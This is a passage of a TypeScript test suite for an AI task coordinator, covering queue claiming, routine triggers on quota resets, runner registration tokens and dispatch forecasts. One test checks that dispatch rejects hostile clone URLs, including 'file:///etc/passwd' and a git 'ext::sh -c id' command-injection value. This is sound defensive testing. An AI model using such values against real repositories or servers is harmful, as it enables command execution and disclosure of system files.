          .filter((task) => task.originId === rt.id && task.repositoryId === 'repo-b');
        assert.equal(
          repoBTasks.length,
          1,
          'the repo that became active during the first dispatch must be skipped'
        );
      } finally {
        db.close();
        cleanup();
      }
    });

    it('keeps a pool available to later routines when an earlier routine enqueues nothing', async () => {
      const { db, cleanup, coordinator } = multiRepoFixture();
      try {
        const blocked = coordinator.queue.createRoutineTask({
          title: 'Cannot Enqueue',
          prompt: 'Invalid repository target',
          repositoryId: '...',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
          triggerBeforeResetHours: 12,
        });
        const runnable = coordinator.queue.createRoutineTask({
          title: 'Can Enqueue',
          prompt: 'Sweep repo-a',
          repositoryId: 'repo-a',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
          triggerBeforeResetHours: 12,
        });

        const spawned = await coordinator.triggerEligibleRoutines([liveSnapshot(liveResetTime())]);
        assert.equal(spawned.length, 1);
        assert.equal(spawned[0]?.originId, runnable.id);
        assert.equal(coordinator.queue.getRoutineTask(blocked.id)?.lastTaskId, undefined);
      } finally {
        db.close();
        cleanup();
      }
    });

    it('truncates prompt and error on a code-point boundary without leaving a lone high surrogate', () => {
      const { db, cleanup, coordinator } = multiRepoFixture();
      try {
        // Place a surrogate pair straddling index 20000 (prompt cap) and index 4000 (error cap).
        const longPrompt = `${'a'.repeat(19999)}😀tail`;
        const task = coordinator.queue.enqueue({
          repositoryId: 'repo-a',
          repositoryName: 'repo-a',
          prompt: longPrompt,
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
        });

        assert.equal(task.prompt.length, 19999);
        assert.equal(task.prompt, 'a'.repeat(19999));

        const claimed = coordinator.queue.claimNext({ runnerId: 'runner-1' });
        assert.ok(claimed);

        const longError = `${'e'.repeat(3999)}😀tail`;
        const updated = coordinator.queue.updateTaskStatus(claimed.id, {
          status: 'failed',
          runnerId: 'runner-1',
          error: longError,
        });

        assert.equal(updated?.applied, true);
        assert.equal(updated?.task?.error?.length, 3999);
        assert.equal(updated?.task?.error, 'e'.repeat(3999));
      } finally {
        db.close();
        cleanup();
      }
    });
  });

  it('rejects disallowed cloneUrl schemes in dispatch without enqueuing a task', async () => {
    return withTempDir('coord_clone_url_guard_', async (dir) => {
      const dbPath = path.join(dir, 'test.db');
      const store = new ConfigStore(dbPath, {});
      store.setOverride('coordinatorEnabled', true);
      const coordinator = new Coordinator({ configStore: store });

      try {
        for (const badUrl of ['file:///etc/passwd', '/local/path', 'ext::sh -c id']) {
          const res = await coordinator.dispatch({
            repositoryId: 'agylity',
            cloneUrl: badUrl,
            prompt: 'Inspect',
            allowOverage: true,
          });
          assert.equal(res.success, false, badUrl);
          assert.equal(res.code, 'EXECUTION_FAILED');
          assert.match(res.error ?? '', /cloneUrl must use/);
        }
        assert.equal(coordinator.queue.listTasks({}).length, 0);
      } finally {
        store.close();
      }
    });
  });
});

const quietLog = { debug() {}, info() {}, warn() {}, error() {} } as any;

const createTracker = (seed?: string) => {
  const store = new Map<string, string>();
  if (seed !== undefined) store.set('burnKickAnnouncedCycles', seed);
  return createBurnKickTracker({
    runtime: {
      get: (key) => store.get(key),
      set: (key, value) => {
        store.set(key, value);
      },
    },
    log: quietLog,
    notifier: () => undefined,
    resolveConfig: () => ({}) as any,
    getActivePools: () => [],
  });
};

describe('Coordinator: burn-kick announced cycles', () => {
  it('rejects persisted primitives, arrays and null', () => {
    for (const seed of ['5', '"x"', '[]', 'null']) {
      assert.deepEqual(createTracker(seed).readCycles(), {}, `seed ${seed}`);
    }
  });

  it('keeps only string-valued entries from a persisted object', () => {
    const cycles = createTracker('{"gemini":"2026-01-01T00:00:00Z","bad":5}').readCycles();

    assert.deepEqual(cycles, { gemini: '2026-01-01T00:00:00Z' });
  });

  it('returns an empty map when nothing was persisted', () => {
    assert.deepEqual(createTracker().readCycles(), {});
    assert.deepEqual(createTracker('').readCycles(), {});
  });
});

const cascade = [{ model: 'gemini-4-hydrogen', effort: 'medium' }] as const;

describe('Queue and runner registry regressions', () => {
  it('expires a queued stacked backlog task during claim without a nested transaction failure', () => {
    return withQueue('queue_expiry_nested_', ({ queue }) => {
      const origin = queue.createBacklogTask({
        title: 'Stacked',
        prompt: 'Ship it',
        repositoryId: 'agylity',
        cascade: [...cascade],
        maxAttempts: 2,
      });
      const first = queue.spawnBacklogTask(
        {
          repositoryName: 'agylity',
          prompt: 'Ship it',
          tier: 'backlog',
          originId: origin.id,
          cascade: [...cascade],
        },
        { id: origin.id, attemptCount: 1 }
      );
      assert.equal(queue.claimNext({ runnerId: 'runner-1' })?.id, first.id);

      const stacked = queue.spawnBacklogTask(
        {
          repositoryName: 'agylity',
          prompt: 'Ship it again',
          tier: 'backlog',
          originId: origin.id,
          cascade: [...cascade],
          expiresAt: new Date(Date.now() - 1000).toISOString(),
        },
        { id: origin.id, attemptCount: 1 }
      );

      assert.equal(queue.claimNext({ runnerId: 'runner-2' }), null);
      assert.equal(queue.getTask(stacked.id)?.status, 'aborted');
      assert.equal(queue.getBacklogTask(origin.id)?.status, 'dispatched');
      assert.equal(queue.getBacklogTask(origin.id)?.attemptCount, 1);
    });
  });

  it('binds a registration token to the first runner that exchanges it', () => {
    return withQueue('registry_token_bind_', ({ queue }) => {
      const token = queue.runners.createRegistrationToken({});
      queue.runners.exchangeRegistrationToken({
        registrationToken: token.registrationToken,
        runnerId: 'r1',
      });

      assert.throws(
        () =>
          queue.runners.exchangeRegistrationToken({
            registrationToken: token.registrationToken,
            runnerId: 'r2',
          }),
        RegistrationTokenError
      );

      // Crash recovery: the same runner may exchange again until it authenticates once.
      const again = queue.runners.exchangeRegistrationToken({
        registrationToken: token.registrationToken,
        runnerId: 'r1',
      });
      assert.equal(again.runner.runnerId, 'r1');

      queue.runners.markRegistrationTokenUsed('r1');
      assert.throws(
        () =>
          queue.runners.exchangeRegistrationToken({
            registrationToken: token.registrationToken,
            runnerId: 'r1',
          }),
        RegistrationTokenError
      );
    });
  });

  it('resumes the bound runner when an anonymous crash recovery re-exchanges its token', () => {
    return withQueue('registry_token_anonymous_', ({ queue }) => {
      const token = queue.runners.createRegistrationToken({});
      const first = queue.runners.exchangeRegistrationToken({
        registrationToken: token.registrationToken,
      });
      const retry = queue.runners.exchangeRegistrationToken({
        registrationToken: token.registrationToken,
      });
      assert.equal(retry.runner.runnerId, first.runner.runnerId);
    });
  });

  it('preserves busy status when re-registering a runner that holds an active task', () => {
    return withQueue('registry_token_busy_', ({ queue }) => {
      const initial = queue.runners.createRegistrationToken({});
      queue.runners.exchangeRegistrationToken({
        registrationToken: initial.registrationToken,
        runnerId: 'r-busy',
      });
      queue.runners.markRegistrationTokenUsed('r-busy');

      const task = queue.enqueue({
        prompt: 'Keep runner busy across re-registration',
        repositoryId: 'owner/repo',
        repositoryName: 'owner/repo',
      });
      const claimed = queue.claimNext({ runnerId: 'r-busy' });
      assert.equal(claimed?.id, task.id);
      assert.equal(queue.runners.getRunner('r-busy')?.status, 'busy');
      assert.equal(queue.runners.getRunner('r-busy')?.activeTaskId, task.id);

      const rotated = queue.runners.createRegistrationToken({});
      const result = queue.runners.exchangeRegistrationToken({
        registrationToken: rotated.registrationToken,
        runnerId: 'r-busy',
      });

      assert.equal(result.runner.activeTaskId, task.id);
      assert.equal(result.runner.status, 'busy');
    });
  });

  it('clamps a huge registration token TTL instead of throwing a RangeError', () => {
    return withQueue('registry_token_ttl_', ({ queue }) => {
      const before = Date.now();
      const token = queue.runners.createRegistrationToken({ ttlMs: 9e15 });
      const expiresMs = Date.parse(token.expiresAt);
      assert.ok(Number.isFinite(expiresMs));
      assert.ok(expiresMs > before);
      assert.ok(expiresMs <= before + MAX_REGISTRATION_TOKEN_TTL_MS + 5000);
    });
  });

  it('rejects a huge registration-token TTL through the control plane with 400', async () => {
    return withTempDir('web_registry_ttl_', async (dir) => {
      const store = new ConfigStore(path.join(dir, 'test.db'), {});
      const { server, port } = await startWebServer({
        configStore: store,
        host: '127.0.0.1',
        port: 0,
      });

      try {
        const jsonCases = [{ ttlMs: 9e15 }, { ttlMs: -5 }, { ttlMs: '9e15' }, { ttlMs: 0 }];
        for (const payload of jsonCases) {
          const res = await ky.post(`http://127.0.0.1:${port}/api/runners/registration-token`, {
            json: payload,
            retry: 0,
            throwHttpErrors: false,
          });
          assert.equal(res.status, 400, JSON.stringify(payload));
        }
        const overflow = await ky.post(`http://127.0.0.1:${port}/api/runners/registration-token`, {
          body: '{"ttlMs":1e400}',
          headers: { 'Content-Type': 'application/json' },
          retry: 0,
          throwHttpErrors: false,
        });
        assert.equal(overflow.status, 400);
      } finally {
        await closeWebServer(server);

        store.close();
      }
    });
  });
  it('settles a deleted queued backlog task back to pending and refunds its attempt', () => {
    return withQueue('queue_delete_backlog_', ({ queue }) => {
      const origin = queue.createBacklogTask({
        title: 'Delete queued',
        prompt: 'Ship it',
        repositoryId: 'agylity',
        cascade: [...cascade],
        maxAttempts: 2,
      });
      const task = queue.spawnBacklogTask(
        {
          repositoryName: 'agylity',
          prompt: 'Ship it',
          tier: 'backlog',
          originId: origin.id,
          cascade: [...cascade],
        },
        { id: origin.id, attemptCount: 1 }
      );

      assert.equal(queue.deleteTask(task.id).deleted, true);
      const settled = queue.getBacklogTask(origin.id);
      assert.equal(settled?.status, 'pending');
      assert.equal(settled?.attemptCount, 0);
      assert.equal(settled?.swarmTaskId, undefined);
      assert.equal(queue.getTask(task.id), undefined);
    });
  });

  it('clears a routine last-task pointer when its queued task is deleted', () => {
    return withQueue('queue_delete_routine_', ({ queue }) => {
      const routine = queue.createRoutineTask({
        title: 'Routine',
        prompt: 'Do routine work',
        repositoryId: 'agylity',
        cascade: [...cascade],
      });
      const task = queue.enqueue({
        repositoryName: 'agylity',
        prompt: 'Do routine work',
        tier: 'routine',
        originId: routine.id,
        cascade: [...cascade],
      });
      queue.updateRoutineTask(routine.id, { lastTaskId: task.id });

      assert.equal(queue.deleteTask(task.id).deleted, true);
      assert.equal(queue.getRoutineTask(routine.id)?.lastTaskId, undefined);
    });
  });

  it('reconciles dispatched backlog rows on repository rename and removal', () => {
    return withQueue('queue_reconcile_dispatched_', ({ queue }) => {
      const renamed = queue.createBacklogTask({
        title: 'Renamed target',
        prompt: 'Run on the renamed repository',
        repositoryId: 'old-id',
        cascade: [...cascade],
      });
      const removed = queue.createBacklogTask({
        title: 'Removed target',
        prompt: 'Run on the removed repository',
        repositoryId: 'gone-id',
        cascade: [...cascade],
      });
      queue.updateBacklogTask(renamed.id, { status: 'dispatched', swarmTaskId: 'task-renamed' });
      queue.updateBacklogTask(removed.id, { status: 'dispatched', swarmTaskId: 'task-removed' });

      const result = queue.reconcileRepositoryReferences({
        renames: [{ from: 'old-id', to: 'new-id' }],
        removed: ['gone-id'],
      });

      assert.equal(result.backlogUpdated, 1);
      assert.equal(result.backlogCanceled.length, 1);
      assert.equal(result.backlogCanceled[0]?.id, removed.id);
      assert.equal(queue.getBacklogTask(renamed.id)?.repositoryId, 'new-id');
      assert.equal(queue.getBacklogTask(renamed.id)?.status, 'dispatched');
      const canceled = queue.getBacklogTask(removed.id);
      assert.equal(canceled?.status, 'canceled');
      assert.match(canceled?.lastError ?? '', /was removed from configuration/);
    });
  });

  it('clears a dangling backlog swarm_task_id when a claimed backlog task is deleted', () => {
    return withQueue('queue_delete_claimed_backlog_', ({ queue }) => {
      const origin = queue.createBacklogTask({
        title: 'Claimed delete',
        prompt: 'Ship it',
        repositoryId: 'agylity',
        cascade: [...cascade],
        maxAttempts: 2,
      });
      const task = queue.spawnBacklogTask(
        {
          repositoryName: 'agylity',
          prompt: 'Ship it',
          tier: 'backlog',
          originId: origin.id,
          cascade: [...cascade],
        },
        { id: origin.id, attemptCount: 1 }
      );
      assert.equal(queue.claimNext({ runnerId: 'runner-delete' })?.id, task.id);
      assert.equal(
        queue.updateTaskStatus(task.id, { status: 'completed', runnerId: 'runner-delete' })
          ?.applied,
        true
      );
      assert.equal(queue.getBacklogTask(origin.id)?.swarmTaskId, task.id);

      assert.equal(queue.deleteTask(task.id).deleted, true);
      assert.equal(queue.getBacklogTask(origin.id)?.swarmTaskId, undefined);
      assert.deepEqual(
        queue.listBacklogTasks().filter((row) => row.swarmTaskId === task.id),
        []
      );
    });
  });

  it('does not double-refund attemptCount or clobber lastError when deleting an already-aborted unclaimed backlog run', () => {
    return withQueue('queue_delete_aborted_unclaimed_backlog_', ({ queue }) => {
      const origin = queue.createBacklogTask({
        title: 'Already aborted unclaimed',
        prompt: 'Ship it',
        repositoryId: 'agylity',
        cascade: [...cascade],
        maxAttempts: 3,
      });
      // Simulate an earlier failed claimed run so attemptCount is 1, then a second spawn bumps it to 2.
      queue.updateBacklogTask(origin.id, { attemptCount: 1, lastError: 'Prior failure' });
      const task = queue.spawnBacklogTask(
        {
          repositoryName: 'agylity',
          prompt: 'Ship it',
          tier: 'backlog',
          originId: origin.id,
          cascade: [...cascade],
          expiresAt: new Date(Date.now() - 1000).toISOString(),
        },
        { id: origin.id, attemptCount: 2 }
      );

      // Reaping the expired queued task aborts it and refunds the second attempt (2 -> 1).
      const reaped = queue.reapExpiredQueuedTasks(Date.now());
      assert.equal(reaped.length, 1);
      const afterAbort = queue.getBacklogTask(origin.id);
      assert.equal(afterAbort?.status, 'pending');
      assert.equal(afterAbort?.attemptCount, 1);
      assert.match(afterAbort?.lastError ?? '', /Expired/);

      // Deleting that already-aborted unclaimed run must NOT refund again (1 -> 0) or clobber lastError.
      assert.equal(queue.deleteTask(task.id).deleted, true);
      const afterDelete = queue.getBacklogTask(origin.id);
      assert.equal(afterDelete?.status, 'pending');
      assert.equal(afterDelete?.attemptCount, 1);
      assert.equal(afterDelete?.lastError, afterAbort?.lastError);
    });
  });

  it('invalidates a bound unconsumed registration token when its runner is revoked', () => {
    return withQueue('registry_token_revoke_', ({ queue }) => {
      const token = queue.runners.createRegistrationToken({});
      queue.runners.exchangeRegistrationToken({
        registrationToken: token.registrationToken,
        runnerId: 'r1',
      });
      assert.equal(queue.runners.revokeRunner('r1'), true);

      assert.throws(
        () =>
          queue.runners.exchangeRegistrationToken({
            registrationToken: token.registrationToken,
            runnerId: 'r1',
          }),
        RegistrationTokenError
      );
      assert.throws(
        () =>
          queue.runners.exchangeRegistrationToken({
            registrationToken: token.registrationToken,
          }),
        RegistrationTokenError
      );
    });
  });

  it('stores only positive integer GitHub issue numbers on backlog tasks', () => {
    return withQueue('queue_issue_number_', ({ queue }) => {
      const created = queue.createBacklogTask({
        title: 'Issue',
        prompt: 'Fix it',
        repositoryId: 'agylity',
        cascade: [...cascade],
        githubIssueNumber: 1.5,
      });
      assert.equal(created.githubIssueNumber, undefined);

      assert.equal(
        queue.updateBacklogTask(created.id, { githubIssueNumber: 12 })?.githubIssueNumber,
        12
      );
      assert.equal(
        queue.updateBacklogTask(created.id, { githubIssueNumber: 1.5 })?.githubIssueNumber,
        12
      );
      assert.equal(
        queue.updateBacklogTask(created.id, { githubIssueNumber: 0 })?.githubIssueNumber,
        12
      );
      assert.equal(
        queue.updateBacklogTask(created.id, { githubIssueNumber: null })?.githubIssueNumber,
        undefined
      );
    });
  });
});

const makeCoordinator = (
  dir: string,
  options: { defaultDispatchModel?: string; notifier?: any } = {}
) => {
  const db = new AppDatabase(path.join(dir, 'test.db'));
  const configStore = new ConfigStore(db, {
    coordinatorEnabled: true,
    defaultDispatchModel: options.defaultDispatchModel ?? 'claude-sonnet-5-5',
    poolGroupPolicies: {
      claude: { alertsEnabled: true, dispatchEnabled: true },
      gemini: { alertsEnabled: true, dispatchEnabled: true },
    },
    repositories: [{ id: 'agylity', name: 'OtterBoops/agylity', path: dir, defaultBranch: 'main' }],
  });
  const coordinator = new Coordinator({
    configStore,
    ...(options.notifier ? { notifier: options.notifier } : {}),
  });
  return { db, configStore, coordinator };
};

const unopenedPool = (poolGroup: 'gemini' | 'claude', fraction = 1): QuotaSnapshot => ({
  poolId: poolGroup,
  poolGroup,
  displayName: poolGroup === 'claude' ? 'Claude and GPT models' : 'Gemini Models',
  remainingFraction: fraction,
  resetTime: '',
  hoursUntilReset: 0,
  models: [],
});

const openPool = (
  poolGroup: 'gemini' | 'claude',
  resetTime: string,
  fraction = 0.5,
  hoursUntilReset = 10
): QuotaSnapshot => ({
  poolId: poolGroup,
  poolGroup,
  displayName: poolGroup === 'claude' ? 'Claude and GPT models' : 'Gemini Models',
  remainingFraction: fraction,
  resetTime,
  hoursUntilReset,
  models: [],
});

describe('Routine on_reset trigger mode', () => {
  it('fires once on an unopened pool, stamps unopened, bounds expiry and skips burn kick', async () => {
    return withTempDir('onreset_unopened_', async (dir) => {
      const notices: InfoNotice[] = [];
      const { db, coordinator } = makeCoordinator(dir, {
        notifier: {
          channelName: 'test',
          initialize: async () => {},
          notifyQuotaAlert: async () => ({ delivered: true, results: {} }),
          notifyDispatchStatus: async () => {},
          notifyInfo: async (notice: InfoNotice) => {
            notices.push(notice);
          },
          shutdown: async () => {},
        },
      });
      try {
        const rt = coordinator.queue.createRoutineTask({
          title: 'On Reset Routine',
          prompt: 'Run on a fresh pool',
          repositoryId: 'agylity',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'medium' }],
          triggerBeforeResetHours: 1,
          minHeadroomPercent: 10,
          triggerMode: 'on_reset',
        });

        const before = Date.now();
        const spawned = await coordinator.triggerEligibleRoutines([unopenedPool('claude')]);
        assert.equal(spawned.length, 1);
        const task = spawned[0]!;
        assert.equal(task.tier, 'routine');
        assert.equal(task.scheduleMode, 'immediate');
        assert.ok(task.expiresAt, 'an on_reset spawn must carry a bounded expiry');
        const ttl = Date.parse(task.expiresAt) - before;
        assert.ok(ttl > 60 * 60 * 1000 && ttl < 3 * 60 * 60 * 1000, `expected ~2h TTL, got ${ttl}`);
        assert.equal(notices.length, 0, 'on_reset spawns never announce a burn kick');

        const stamped = coordinator.queue.getRoutineTask(rt.id)!;
        assert.equal(stamped.lastTriggeredCycles.claude, 'unopened');
        assert.equal(stamped.lastTriggeredResetTime, 'unopened');
      } finally {
        db.close();
      }
    });
  });

  it('never loops within the same cycle after completion', async () => {
    return withTempDir('onreset_no_loop_', async (dir) => {
      const { db, coordinator } = makeCoordinator(dir);
      try {
        const rt = coordinator.queue.createRoutineTask({
          title: 'No loop',
          prompt: 'Run once',
          repositoryId: 'agylity',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'medium' }],
          minHeadroomPercent: 10,
          triggerMode: 'on_reset',
        });
        const resetTime = new Date(Date.now() + 48 * 3_600_000).toISOString();
        const snapshots = [openPool('claude', resetTime)];

        const first = await coordinator.triggerEligibleRoutines(snapshots);
        assert.equal(first.length, 1);
        await coordinator.reportTaskStatus(first[0]!.id, { status: 'completed' });

        const second = await coordinator.triggerEligibleRoutines(snapshots);
        assert.equal(second.length, 0, 'on_reset must not re-arm inside the same weekly cycle');
        assert.equal(
          coordinator.computeRoutineEligibility(coordinator.queue.getRoutineTask(rt.id)!, snapshots)
            .state,
          'cycle_complete'
        );

        await new Promise((resolve) => setTimeout(resolve, 0));
        const nextCycle = [
          openPool('claude', new Date(Date.now() + 168 * 3_600_000).toISOString()),
        ];
        const third = await coordinator.triggerEligibleRoutines(nextCycle);
        assert.equal(third.length, 1);
      } finally {
        db.close();
      }
    });
  });

  it('does not re-arm an unopened cycle after completion', async () => {
    return withTempDir('onreset_no_loop_unopened_', async (dir) => {
      const { db, coordinator } = makeCoordinator(dir);
      try {
        coordinator.queue.createRoutineTask({
          title: 'No loop unopened',
          prompt: 'Run once',
          repositoryId: 'agylity',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'medium' }],
          triggerMode: 'on_reset',
        });
        const first = await coordinator.triggerEligibleRoutines([unopenedPool('claude')]);
        assert.equal(first.length, 1);
        await coordinator.reportTaskStatus(first[0]!.id, { status: 'completed' });
        const second = await coordinator.triggerEligibleRoutines([unopenedPool('claude')]);
        assert.equal(second.length, 0);
      } finally {
        db.close();
      }
    });
  });

  it('promotes an unopened stamp to the weekly resetTime before ticks so the opened pool does not double-fire', async () => {
    return withTempDir('onreset_promote_', async (dir) => {
      const { db, coordinator } = makeCoordinator(dir);
      try {
        const rt = coordinator.queue.createRoutineTask({
          title: 'Promote me',
          prompt: 'Run once',
          repositoryId: 'agylity',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'medium' }],
          triggerMode: 'on_reset',
        });

        const first = await coordinator.triggerEligibleRoutines([unopenedPool('claude')]);
        assert.equal(first.length, 1);
        await coordinator.reportTaskStatus(first[0]!.id, { status: 'completed' });

        const resetTime = new Date(Date.now() + 6 * 24 * 3_600_000).toISOString();
        coordinator.onQuotaUpdated([openPool('claude', resetTime)]);

        const promoted = coordinator.queue.getRoutineTask(rt.id)!;
        assert.equal(promoted.lastTriggeredCycles.claude, resetTime);
        assert.equal(promoted.lastTriggeredResetTime, resetTime);

        await coordinator.triggerEligibleAutonomousTasks([openPool('claude', resetTime)]);
        const tasks = coordinator.queue
          .listTasks({ limit: 10 })
          .filter((task) => task.originId === rt.id);
        assert.equal(tasks.length, 1, 'opening the pool must not fire a second run');
      } finally {
        db.close();
      }
    });
  });

  it('holds on a 0% short-term cooldown even with full weekly headroom', async () => {
    return withTempDir('onreset_5h_cooldown_', async (dir) => {
      const { db, coordinator } = makeCoordinator(dir);
      try {
        const rt = coordinator.queue.createRoutineTask({
          title: 'Cooldown gate',
          prompt: 'Wait for the 5h window',
          repositoryId: 'agylity',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'medium' }],
          minHeadroomPercent: 10,
          triggerMode: 'on_reset',
        });
        const cooldown: QuotaSnapshot = {
          ...unopenedPool('claude', 1),
          shortTerm: {
            bucketId: '3p-5h',
            displayName: '5-Hour',
            remainingFraction: 0,
            resetTime: '',
          },
        };
        assert.equal((await coordinator.triggerEligibleRoutines([cooldown])).length, 0);
        assert.equal(
          coordinator.computeRoutineEligibility(coordinator.queue.getRoutineTask(rt.id)!, [
            cooldown,
          ]).state,
          'low_headroom'
        );
        assert.equal(
          coordinator.queue.getRoutineTask(rt.id)!.lastTriggeredCycles.claude,
          undefined
        );

        const recovered: QuotaSnapshot = {
          ...cooldown,
          shortTerm: { ...cooldown.shortTerm!, remainingFraction: 0.4 },
        };
        const spawned = await coordinator.triggerEligibleRoutines([recovered]);
        assert.equal(spawned.length, 1);
      } finally {
        db.close();
      }
    });
  });

  it('seeds active pools mid-week while leaving unopened pools to fire on the next tick', async () => {
    return withTempDir('onreset_seed_', async (dir) => {
      const { db, coordinator } = makeCoordinator(dir);
      try {
        const resetTime = new Date(Date.now() + 3 * 24 * 3_600_000).toISOString();
        await coordinator.triggerEligibleAutonomousTasks([
          openPool('claude', resetTime),
          unopenedPool('gemini'),
        ]);

        const created = coordinator.queue.createRoutineTask({
          title: 'Multi pool seed',
          prompt: 'Run on either pool',
          repositoryId: 'agylity',
          cascade: [
            { model: 'claude-sonnet-5-5', effort: 'medium' },
            { model: 'gemini-4-hydrogen', effort: 'medium' },
          ],
          triggerMode: 'on_reset',
        });
        const seeded = coordinator.seedOnResetRoutineCycles(created);
        assert.equal(seeded.lastTriggeredCycles.claude, resetTime);
        assert.equal(seeded.lastTriggeredCycles.gemini, undefined);

        const spawned = await coordinator.triggerEligibleRoutines([
          openPool('claude', resetTime),
          unopenedPool('gemini'),
        ]);
        assert.equal(spawned.length, 1);
        assert.equal(spawned[0]!.poolGroup, 'gemini');
        const stamped = coordinator.queue.getRoutineTask(created.id)!;
        assert.equal(stamped.lastTriggeredCycles.claude, resetTime);
        assert.equal(stamped.lastTriggeredCycles.gemini, 'unopened');
      } finally {
        db.close();
      }
    });
  });

  it('rejects manual pre_reset dispatch when no targeted pool reports a reset deadline', async () => {
    return withTempDir('pre_reset_refusal_', async (dir) => {
      const { db, coordinator } = makeCoordinator(dir, {
        defaultDispatchModel: 'claude-sonnet-5-5',
      });
      try {
        await coordinator.triggerEligibleAutonomousTasks([unopenedPool('claude')]);
        const refused = await coordinator.dispatch({
          repositoryId: 'agylity',
          prompt: 'Burn nothing forever',
          scheduleMode: 'pre_reset',
        });
        assert.equal(refused.success, false);
        assert.equal(refused.code, 'QUOTA_BURN_CONDITIONS_NOT_MET');
        assert.match(String(refused.error), /reset deadline/);
        assert.equal(coordinator.queue.listTasks({ limit: 10 }).length, 0);

        const refusedNoTelemetry = await coordinator.dispatch({
          repositoryId: 'agylity',
          prompt: 'No telemetry either',
          scheduleMode: 'pre_reset',
        });
        assert.equal(refusedNoTelemetry.success, false);
        assert.equal(refusedNoTelemetry.code, 'QUOTA_BURN_CONDITIONS_NOT_MET');
      } finally {
        db.close();
      }
    });
  });

  it('pre_reset eligibility prefers the soonest active countdown over a sibling no-deadline message', async () => {
    return withTempDir('routine_mask_', async (dir) => {
      const { db, coordinator } = makeCoordinator(dir);
      try {
        const rt = coordinator.queue.createRoutineTask({
          title: 'Multi hop',
          prompt: 'Prefer live countdown',
          repositoryId: 'agylity',
          cascade: [
            { model: 'claude-sonnet-5-5', effort: 'medium' },
            { model: 'gemini-4-hydrogen', effort: 'medium' },
          ],
          triggerBeforeResetHours: 4,
          minHeadroomPercent: 10,
        });
        const eligibility = coordinator.computeRoutineEligibility(rt, [
          unopenedPool('claude'),
          openPool('gemini', new Date(Date.now() + 10 * 3_600_000).toISOString(), 0.8, 10),
        ]);
        assert.equal(eligibility.state, 'waiting_window');
        assert.match(eligibility.detail, /Reset in 10\.0h/);
        assert.doesNotMatch(eligibility.detail, /no pending reset deadline/);

        const soonest = coordinator.computeRoutineEligibility(rt, [
          openPool('claude', new Date(Date.now() + 20 * 3_600_000).toISOString(), 0.8, 20),
          openPool('gemini', new Date(Date.now() + 10 * 3_600_000).toISOString(), 0.8, 10),
        ]);
        assert.equal(soonest.state, 'waiting_window');
        assert.match(soonest.detail, /Reset in 10\.0h/);
      } finally {
        db.close();
      }
    });
  });

  it('prefers a ready routine over an upcoming burn window and an under-floor pool', () => {
    const nowMs = Date.parse('2026-12-20T12:00:00.000Z');
    const base = {
      nowMs,
      coordinatorEnabled: true,
      routinesEnabled: true,
      authRequired: false,
      defaultModel: 'claude-sonnet-5-5',
      minDispatchHeadroomPercent: 10,
      quotaBurnMaxHours: 12,
      allowOverage: false,
      poolGroupPolicies: {
        gemini: { alertsEnabled: true, dispatchEnabled: true },
        claude: { alertsEnabled: true, dispatchEnabled: true },
      },
      autonomy: { quenched: false, remainingMs: 0 },
      runnersOnline: 1,
      activeRuns: [],
      catalog: CANONICAL_AGY_MODELS,
      backlog: {
        pendingItems: [],
        activeRepositoryIds: [],
        activeCount: 0,
        concurrency: 'single' as const,
        minHeadroomPercent: 10,
      },
      routines: [
        {
          enabled: true,
          eligibility: { state: 'ready' as const, label: 'Ready', detail: 'Dispatches on Claude' },
        },
      ],
    };

    const upcoming = computeDispatchForecast({
      ...base,
      quotas: [
        { ...unopenedPool('claude'), models: ['claude-sonnet-5-5'] },
        openPool('gemini', new Date(nowMs + 48 * 3_600_000).toISOString(), 0.8, 48),
      ],
    });
    assert.equal(upcoming.state, 'armed');
    assert.match(upcoming.headline, /Routine ready/);
    assert.doesNotMatch(upcoming.headline, /Swarm ready/);

    const underFloor = computeDispatchForecast({
      ...base,
      quotas: [
        { ...unopenedPool('claude'), models: ['claude-sonnet-5-5'] },
        openPool('gemini', new Date(nowMs + 48 * 3_600_000).toISOString(), 0.05, 48),
      ],
    });
    assert.equal(underFloor.state, 'armed');
    assert.match(underFloor.headline, /Routine ready/);
    assert.doesNotMatch(underFloor.headline, /below 10% dispatch floor/);
  });

  it('explains unopened and seeded mid-week on_reset cycles as waiting, not burned', async () => {
    return withTempDir('onreset_copy_', async (dir) => {
      const { db, coordinator } = makeCoordinator(dir);
      try {
        const unopenedRoutine = coordinator.queue.createRoutineTask({
          title: 'Unopened copy',
          prompt: 'Run once',
          repositoryId: 'agylity',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'medium' }],
          triggerMode: 'on_reset',
        });
        const spawned = await coordinator.triggerEligibleRoutines([unopenedPool('claude')]);
        assert.equal(spawned.length, 1);
        await coordinator.reportTaskStatus(spawned[0]!.id, { status: 'completed' });

        const unopenedEligibility = coordinator.computeRoutineEligibility(
          coordinator.queue.getRoutineTask(unopenedRoutine.id)!,
          [unopenedPool('claude')]
        );
        assert.equal(unopenedEligibility.state, 'cycle_complete');
        assert.equal(
          unopenedEligibility.detail,
          'Waiting for Claude and GPT models reset window to appear after opening run.'
        );

        const resetTime = new Date(Date.now() + 4 * 24 * 3_600_000).toISOString();
        await coordinator.triggerEligibleAutonomousTasks([openPool('claude', resetTime)]);
        const seededRoutine = coordinator.seedOnResetRoutineCycles(
          coordinator.queue.createRoutineTask({
            title: 'Seeded copy',
            prompt: 'Wait for reset',
            repositoryId: 'agylity',
            cascade: [{ model: 'claude-sonnet-5-5', effort: 'medium' }],
            triggerMode: 'on_reset',
          })
        );
        assert.equal(seededRoutine.lastTriggeredCycles.claude, resetTime);
        const seededEligibility = coordinator.computeRoutineEligibility(seededRoutine, [
          openPool('claude', resetTime),
        ]);
        assert.equal(seededEligibility.state, 'cycle_complete');
        assert.equal(
          seededEligibility.detail,
          `Waiting for the next weekly reset on Claude and GPT models (current cycle ends ${resetTime}).`
        );
      } finally {
        db.close();
      }
    });
  });

  it('shows an unopened pool with an armed on_reset routine as ready in the forecast', () => {
    const nowMs = Date.parse('2026-12-20T12:00:00.000Z');
    const forecast = computeDispatchForecast({
      nowMs,
      coordinatorEnabled: true,
      routinesEnabled: true,
      authRequired: false,
      quotas: [
        {
          ...unopenedPool('claude'),
          models: ['claude-sonnet-5-5'],
        },
      ],
      defaultModel: 'claude-sonnet-5-5',
      minDispatchHeadroomPercent: 10,
      quotaBurnMaxHours: 12,
